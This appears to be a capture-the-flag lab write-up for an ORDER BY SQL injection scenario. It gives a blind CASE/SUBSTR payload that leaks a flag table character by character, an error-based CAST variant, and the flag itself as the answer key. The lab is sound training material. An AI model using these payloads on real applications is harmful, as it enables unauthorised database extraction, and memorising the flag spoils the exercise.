# Scenario 006 — SQL injection in ORDER BY clause

**Port:** 8006 · **Difficulty:** medium · **Mode:** white-box · **Vuln:** SQLI-ORDERBY

ORDER BY allows arbitrary expressions. Use CASE+SUBSTR to leak char-by-char:
```
/list?sort=CASE WHEN (SELECT substr(value,1,1) FROM flag)='F' THEN id ELSE price END
```
Or trigger an error with `(SELECT CAST(value AS INTEGER) FROM flag)` to leak directly.

## Flag
`FLAG{c4bd9b8b8dbf7b1039534992d13c1950}`
